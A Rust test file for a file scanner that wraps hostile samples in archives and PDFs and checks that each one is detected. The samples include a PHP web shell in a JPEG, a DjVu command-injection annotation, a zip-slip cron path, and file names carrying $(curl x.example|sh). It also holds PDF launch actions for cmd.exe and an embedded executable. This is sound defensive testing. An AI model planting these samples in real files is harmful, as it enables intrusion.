//! Stage 1 and 2 on real archives, compressed files and PDFs: everything
//! inside is checked, the archive gets its own finding, and findings inside
//! say where they are.

use filia_inspect::{Ruleset, inspect_path};
use std::collections::BTreeSet;
use std::io::Write;

/// A minimal JPEG: start, scan, `data`, end.
fn jpeg(data: &[u8]) -> Vec<u8> {
    let mut v = b"\xFF\xD8\xFF\xDA\0\x08\x01\x01\0\0\x3f\0".to_vec();
    v.extend_from_slice(data);
    v.extend_from_slice(b"\xFF\xD9");
    v
}

const DJVU: &[u8] = b"AT&TFORM\0\0\x01\0DJVUINFO\0\0\0\x0a\0\x01\0\x01\x18\0\x2c\x01\x16\x01ANTa\0\0\0\x20(metadata \"\\c${system('id')};\")";

fn zip(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut w = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    let opt = zip::write::SimpleFileOptions::default();
    for (n, d) in files {
        w.start_file(*n, opt).unwrap();
        w.write_all(d).unwrap();
    }
    w.finish().unwrap().into_inner()
}

fn gzip(d: &[u8]) -> Vec<u8> {
    let mut e = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    e.write_all(d).unwrap();
    e.finish().unwrap()
}

fn tar(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut b = tar::Builder::new(Vec::new());
    for (n, d) in files {
        let mut h = tar::Header::new_gnu();
        h.set_size(d.len() as u64);
        h.set_mode(0o644);
        // set_path refuses "..": write the raw name like an attacker would
        let raw = &mut h.as_old_mut().name;
        raw[..n.len()].copy_from_slice(n.as_bytes());
        h.set_cksum();
        b.append(&h, *d).unwrap();
    }
    b.into_inner().unwrap()
}

/// (rule id, detail) of every finding on `bytes` stored as `name`.
fn findings(name: &str, bytes: &[u8]) -> Vec<(String, String)> {
    // these tests are about opening archives, which is off by default
    filia_inspect::containers::set_open(true);
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join(name);
    std::fs::write(&p, bytes).unwrap();
    let rules = Ruleset::bundled();
    let (_, hits) = inspect_path(&p, &rules).unwrap();
    hits.into_iter()
        .map(|h| (rules.rules[h.rule].info.id.clone(), h.detail))
        .collect()
}

fn ids(f: &[(String, String)]) -> BTreeSet<&str> {
    f.iter().map(|(i, _)| i.as_str()).collect()
}

fn detail<'a>(f: &'a [(String, String)], id: &str) -> &'a str {
    &f.iter()
        .find(|(i, _)| i == id)
        .unwrap_or_else(|| panic!("{id} missing in {f:?}"))
        .1
}

#[test]
fn files_inside_a_zip_are_checked() {
    let mut php = jpeg(b"\x12\x34");
    php.extend_from_slice(b"<?php system($_GET['c']); ?>");
    let z = zip(&[
        ("holiday/beach.jpg", &jpeg(b"\x01\x02")),
        ("holiday/avatar.jpg", &php),
        ("scan.jpg", DJVU),
    ]);
    let f = findings("photos.zip", &z);
    let got = ids(&f);
    for want in ["FM-060", "FM-011", "FM-001"] {
        assert!(got.contains(want), "{want} missing in {f:?}");
    }
    assert!(detail(&f, "FM-011").starts_with("in holiday/avatar.jpg: "));
    assert!(detail(&f, "FM-001").starts_with("in scan.jpg: "));
    assert!(detail(&f, "FM-060").contains("3 file(s)"));
}

#[test]
fn a_clean_archive_gets_only_its_own_finding() {
    let z = zip(&[("a.jpg", &jpeg(b"\x01")), ("b/c.jpg", &jpeg(b"\x02"))]);
    assert_eq!(ids(&findings("a.zip", &z)), BTreeSet::from(["FM-060"]));
    let t = gzip(&tar(&[("a.jpg", &jpeg(b"\x01"))]));
    assert_eq!(ids(&findings("a.tar.gz", &t)), BTreeSet::from(["FM-060"]));
}

#[test]
fn nested_archives_show_the_way_in() {
    // a JPEG+ZIP polyglot inside a tar inside gzip
    let mut poly = jpeg(b"\x01");
    poly.extend(zip(&[("payload.jpg", DJVU)]));
    let t = gzip(&tar(&[("x/poly.jpg", &poly)]));
    let f = findings("backup.tgz", &t);
    let d = detail(&f, "FM-001");
    assert_eq!(
        d.split(": ").next().unwrap(),
        "in backup.tar › x/poly.jpg › data after the end of the JPEG image › payload.jpg",
        "{f:?}"
    );
    assert!(ids(&f).contains("FM-012"), "{f:?}");
}

#[test]
fn compressed_single_files_are_unpacked() {
    let f = findings("scan.jpg.gz", &gzip(DJVU));
    assert!(ids(&f).contains("FM-001"), "{f:?}");
    assert!(detail(&f, "FM-001").starts_with("in scan.jpg: "));
    // bzip2 and xz through their pure-Rust decoders
    let mut bz = bzip2::write::BzEncoder::new(Vec::new(), bzip2::Compression::default());
    bz.write_all(DJVU).unwrap();
    let f = findings("scan.jpg.bz2", &bz.finish().unwrap());
    assert!(ids(&f).contains("FM-001"), "{f:?}");
    let mut xz = lzma_rust2::XzWriter::new(Vec::new(), lzma_rust2::XzOptions::default()).unwrap();
    xz.write_all(DJVU).unwrap();
    let f = findings("scan.jpg.xz", &xz.finish().unwrap());
    assert!(ids(&f).contains("FM-001"), "{f:?}");
}

#[test]
fn seven_zip_members_are_checked() {
    let mut w = sevenz_rust2::ArchiveWriter::new(std::io::Cursor::new(Vec::new())).unwrap();
    w.push_archive_entry(
        sevenz_rust2::ArchiveEntry::new_file("docs/scan.jpg"),
        Some(DJVU),
    )
    .unwrap();
    let b = w.finish().unwrap().into_inner();
    let f = findings("a.7z", &b);
    assert!(ids(&f).contains("FM-060"), "{f:?}");
    assert!(detail(&f, "FM-001").starts_with("in docs/scan.jpg: "));
}

#[test]
fn zip_slip_and_encryption_are_reported() {
    let t = tar(&[("../../etc/cron.d/job", b"* * * * * root id\n")]);
    let f = findings("update.tar", &t);
    assert!(
        detail(&f, "FM-063").contains("../../etc/cron.d/job"),
        "{f:?}"
    );

    let mut w = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    let opt = zip::write::SimpleFileOptions::default()
        .with_aes_encryption(zip::AesMode::Aes256, "infected");
    w.start_file("invoice.jpg", opt).unwrap();
    w.write_all(DJVU).unwrap();
    let z = w.finish().unwrap().into_inner();
    let f = findings("invoice.zip", &z);
    assert!(detail(&f, "FM-061").contains("invoice.jpg"), "{f:?}");
}

#[test]
fn file_names_inside_archives_are_checked() {
    let z = zip(&[("$(curl -s x.example|sh).jpg", &jpeg(b"\x01"))]);
    let f = findings("a.zip", &z);
    assert!(
        f.iter()
            .any(|(i, d)| i.starts_with("FN-") && d.starts_with("in $(curl")),
        "{f:?}"
    );
}

#[test]
fn folder_names_and_undecodable_names_inside_archives_are_checked() {
    // a folder whose name is a shell command
    let z = zip(&[("$(curl -s x.example|sh)/beach.jpg", &jpeg(b"\x01"))]);
    let f = findings("a.zip", &z);
    assert!(
        f.iter()
            .any(|(i, d)| i.starts_with("FN-") && d.contains("folder $(curl")),
        "{f:?}"
    );
    // a tar member whose name is not valid UTF-8
    let mut t = tar(&[("photo.jpg", &jpeg(b"\x01"))]);
    t[1] = 0xFF;
    let mut h = tar::Header::from_byte_slice(&t[..512]).clone();
    h.set_cksum();
    t[..512].copy_from_slice(h.as_bytes());
    let f = findings("a.tar", &t);
    assert!(
        f.iter().any(|(_, d)| d.contains("UTF-8")),
        "invalid name not reported: {f:?}"
    );
}

#[test]
fn old_tar_archives_without_the_ustar_mark_are_opened() {
    let mut b = tar::Builder::new(Vec::new());
    let mut h = tar::Header::new_old();
    h.set_path("x.jpg").unwrap();
    h.set_size(DJVU.len() as u64);
    h.set_mode(0o644);
    h.set_cksum();
    b.append(&h, DJVU).unwrap();
    let t = b.into_inner().unwrap();
    assert_ne!(&t[257..262], b"ustar");
    let f = findings("old.tar", &t);
    assert!(detail(&f, "FM-060").contains("tar archive"), "{f:?}");
    assert!(
        f.iter()
            .any(|(i, d)| i == "FM-001" && d.starts_with("in x.jpg")),
        "{f:?}"
    );
}

fn pdf(objects: &[&[u8]]) -> Vec<u8> {
    let mut v = b"%PDF-1.7\n".to_vec();
    let mut offsets = Vec::new();
    for (i, o) in objects.iter().enumerate() {
        offsets.push(v.len());
        v.extend_from_slice(format!("{} 0 obj\n", i + 1).as_bytes());
        v.extend_from_slice(o);
        v.extend_from_slice(b"\nendobj\n");
    }
    let xref = v.len();
    v.extend_from_slice(format!("xref\n0 {}\n0000000000 65535 f \n", objects.len() + 1).as_bytes());
    for o in offsets {
        v.extend_from_slice(format!("{o:010} 00000 n \n").as_bytes());
    }
    v.extend_from_slice(
        format!(
            "trailer\n<< /Size {} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n",
            objects.len() + 1
        )
        .as_bytes(),
    );
    v
}

fn deflated_stream(dict: &str, data: &[u8]) -> Vec<u8> {
    let mut e = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
    e.write_all(data).unwrap();
    let z = e.finish().unwrap();
    let mut v = format!(
        "<< {dict} /Filter /FlateDecode /Length {} >>\nstream\n",
        z.len()
    )
    .into_bytes();
    v.extend_from_slice(&z);
    v.extend_from_slice(b"\nendstream");
    v
}

#[test]
fn a_plain_pdf_raises_nothing() {
    let p = pdf(&[
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>",
        &deflated_stream("", b"BT /F1 12 Tf 72 712 Td (Hello) Tj ET"),
    ]);
    assert_eq!(ids(&findings("letter.pdf", &p)), BTreeSet::new());
}

#[test]
fn active_content_in_pdfs_is_found() {
    let js = b"var s = unescape('%u9090%u9090'); app.alert(s); this.exportDataObject({cName: 'a', nLaunch: 2});";
    let p = pdf(&[
        b"<< /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R /Names << /EmbeddedFiles << /Names [(invoice.pdf.exe) 5 0 R] >> >> >>",
        b"<< /Type /Pages /Kids [] /Count 0 >>",
        // the keyword is hidden with #xx escapes, the script in a compressed stream
        b"<< /S /J#61vaScript /JS 4 0 R >>",
        &deflated_stream("", js),
        b"<< /Type /Filespec /F (invoice.pdf.exe) /UF (invoice.pdf.exe) /EF << /F 6 0 R >> >>",
        &deflated_stream("/Type /EmbeddedFile", b"MZ\x90\0\x03\0\0\0This program cannot be run in DOS mode"),
    ]);
    let f = findings("statement.pdf", &p);
    let got = ids(&f);
    for want in ["FM-070", "FM-073", "FM-075", "FM-077"] {
        assert!(got.contains(want), "{want} missing in {f:?}");
    }
    // the attached file is checked on its own: its double extension
    assert!(
        f.iter()
            .any(|(i, d)| i.starts_with("FN-")
                && d.starts_with("in attached file invoice.pdf.exe: ")),
        "{f:?}"
    );
}

#[test]
fn keywords_inside_object_streams_are_found() {
    // an object stream: the whole action dictionary is compressed
    let objs = b"3 0 << /S /Launch /F (cmd.exe) /P (/c calc) >>";
    let p = pdf(&[
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [] /Count 0 >>",
        &deflated_stream("/Type /ObjStm /N 1 /First 4", objs),
    ]);
    let f = findings("x.pdf", &p);
    assert!(ids(&f).contains("FM-071"), "{f:?}");
}

#[test]
fn actions_behind_other_filters_and_long_scripts_are_found() {
    // an object stream with an ASCIIHex filter: the keyword scan can't read
    // it, the structured pass can
    let objs = b"4 0 << /S /Launch /F (cmd.exe) /P (/c calc) >>";
    let hex: String = objs.iter().map(|b| format!("{b:02x}")).collect::<String>() + ">";
    let stream = format!(
        "<< /Type /ObjStm /N 1 /First 4 /Filter /ASCIIHexDecode /Length {} >>\nstream\n{hex}\nendstream",
        hex.len()
    );
    let p = pdf(&[
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [] /Count 0 >>",
        stream.as_bytes(),
    ]);
    let f = findings("hex.pdf", &p);
    assert!(ids(&f).contains("FM-071"), "{f:?}");

    // a script of 3 MiB with the dangerous call at its end: searched whole
    let mut js = "var a = 1;\n".repeat(300_000).into_bytes();
    js.extend_from_slice(b"this.exportDataObject({cName: 'a', nLaunch: 2}); eval('app.alert(1)');");
    let p = pdf(&[
        b"<< /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >>",
        b"<< /Type /Pages /Kids [] /Count 0 >>",
        b"<< /S /JavaScript /JS 4 0 R >>",
        &deflated_stream("", &js),
    ]);
    let f = findings("long.pdf", &p);
    assert!(
        f.iter()
            .any(|(i, d)| i == "FM-041" && d.contains(", part 4: ")),
        "the end of the script was not searched: {f:?}"
    );
}

/// zlib data with a 16K window (header 0x68), as some writers produce: valid
/// for every viewer, and once enough to hide an object stream from the scan.
fn zlib_small_window(data: &[u8]) -> Vec<u8> {
    let mut e = flate2::write::DeflateEncoder::new(Vec::new(), flate2::Compression::default());
    e.write_all(data).unwrap();
    let raw = e.finish().unwrap();
    let (mut a, mut b) = (1u32, 0u32);
    for &c in data {
        a = (a + u32::from(c)) % 65521;
        b = (b + a) % 65521;
    }
    // CMF 0x68: deflate, 16K window; FLG 0x05 makes 0x6805 a multiple of 31
    let mut v = vec![0x68, 0x05];
    v.extend_from_slice(&raw);
    v.extend_from_slice(&((b << 16) | a).to_be_bytes());
    v
}

#[test]
fn object_streams_with_a_small_zlib_window_are_scanned() {
    let objs = b"4 0 5 52 << /S /Launch /F (calc.exe) /Next 5 0 R >> << /S /JavaScript /JS (app.alert(1)) >>";
    let z = zlib_small_window(objs);
    let mut stream = format!(
        "<< /Type /ObjStm /N 2 /First 8 /Filter /FlateDecode /Length {} >>\nstream\n",
        z.len()
    )
    .into_bytes();
    stream.extend_from_slice(&z);
    stream.extend_from_slice(b"\nendstream");
    let p = pdf(&[
        b"<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
        b"<< /Type /Pages /Kids [] /Count 0 >>",
        &stream,
    ]);
    let f = findings("window.pdf", &p);
    for want in ["FM-070", "FM-071", "FM-077"] {
        assert!(ids(&f).contains(want), "{want} missing in {f:?}");
    }
}

#[test]
fn padding_and_a_small_zlib_window_together_hide_nothing() {
    let objs = b"4 0 5 52 << /S /Launch /F (calc.exe) /Next 5 0 R >> << /S /JavaScript /JS (app.alert(1)) >>";
    let z = zlib_small_window(objs);
    let mut stream = format!(
        "<< /Type /ObjStm /N 2 /First 8 /Filter /FlateDecode /Length {} >>\nstream\n",
        z.len()
    )
    .into_bytes();
    stream.extend_from_slice(&z);
    stream.extend_from_slice(b"\nendstream");
    let mut p = pdf(&[
        b"<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
        b"<< /Type /Pages /Kids [] /Count 0 >>",
        &stream,
    ]);
    let line = b"% padding padding padding padding padding padding padding padding\n";
    while p.len() < 70 << 20 {
        p.extend_from_slice(line);
    }
    let f = findings("padded-window.pdf", &p);
    for want in ["FM-066", "FM-070", "FM-071", "FM-077"] {
        assert!(ids(&f).contains(want), "{want} missing in {f:?}");
    }
}

#[test]
fn padding_a_pdf_past_the_parser_limit_hides_nothing() {
    let mut p = pdf(&[
        b"<< /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >>",
        b"<< /Type /Pages /Kids [] /Count 0 >>",
        b"<< /S /Launch /F (cmd.exe) /Next 4 0 R >>",
        b"<< /S /JavaScript /JS (app.alert(1)) >>",
    ]);
    // 70 MiB of comment lines after the end
    let line = b"% padding padding padding padding padding padding padding padding\n";
    while p.len() < 70 << 20 {
        p.extend_from_slice(line);
    }
    let f = findings("padded.pdf", &p);
    for want in ["FM-066", "FM-070", "FM-071", "FM-077"] {
        assert!(ids(&f).contains(want), "{want} missing in {f:?}");
    }
    assert!(detail(&f, "FM-066").contains("larger than 64 MiB"), "{f:?}");
}

/// Random damage to archives and PDFs: the unpacking libraries read hostile
/// data, and the checks must neither panic nor hang on it.
#[test]
fn damaged_archives_and_pdfs_never_break_the_checks() {
    let rounds: usize = std::env::var("FILIA_FUZZ_ROUNDS")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(300);
    let mut w = sevenz_rust2::ArchiveWriter::new(std::io::Cursor::new(Vec::new())).unwrap();
    w.push_archive_entry(sevenz_rust2::ArchiveEntry::new_file("a.jpg"), Some(DJVU))
        .unwrap();
    let seven = w.finish().unwrap().into_inner();
    let samples: Vec<(&str, Vec<u8>)> = vec![
        (
            "a.zip",
            zip(&[("a.jpg", &jpeg(b"\x01\x02")), ("b.jpg", DJVU)]),
        ),
        ("a.tgz", gzip(&tar(&[("a.jpg", &jpeg(b"\x01"))]))),
        ("a.7z", seven),
        (
            "a.pdf",
            pdf(&[
                b"<< /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >>",
                b"<< /Type /Pages /Kids [] /Count 0 >>",
                &deflated_stream(
                    "/Type /ObjStm /N 1 /First 4",
                    b"3 0 << /S /JavaScript /JS (x) >>",
                ),
            ]),
        ),
    ];
    filia_inspect::containers::set_open(true);
    let rules = Ruleset::bundled();
    let mut seed = 0x2545_F491_4F6C_DD1Du64;
    let mut next = || {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        seed
    };
    for (name, s) in &samples {
        for round in 0..rounds {
            let mut b = s.clone();
            for _ in 0..1 + next() % 4 {
                let i = (next() as usize) % b.len();
                match next() % 3 {
                    0 => b[i] = next() as u8,
                    1 => b.truncate(i.max(1)),
                    _ => b.insert(i, next() as u8),
                }
            }
            let (a, members) =
                filia_inspect::analyze(&mut filia_inspect::source::SliceBytes(&b), name)
                    .unwrap_or_else(|e| panic!("{name} round {round}: {e}"));
            let _ = rules.evaluate(&a);
            for m in &members {
                let _ = rules.evaluate(&m.analysis);
            }
        }
    }
}

#[test]
fn padding_after_a_jpeg_is_a_signal_not_a_panic() {
    // some cameras pad their JPEGs with zeros or 0xFF after the end: more than
    // 4 KiB of it is reported as trailing:padding (a debug build used to panic
    // because the signal was missing from the vocabulary)
    for fill in [0u8, 0xFF] {
        let mut bytes = jpeg(b"\x12\x34\x56\x78");
        bytes.extend(std::iter::repeat_n(fill, 8192));
        let dir = tempfile::tempdir().unwrap();
        let p = dir.path().join("camera.jpg");
        std::fs::write(&p, &bytes).unwrap();
        let (a, _) = inspect_path(&p, &Ruleset::bundled()).unwrap();
        assert!(
            a.signals.iter().any(|s| s.id == "trailing:padding"),
            "fill {fill:#x}: {:?}",
            a.signals
        );
    }
}
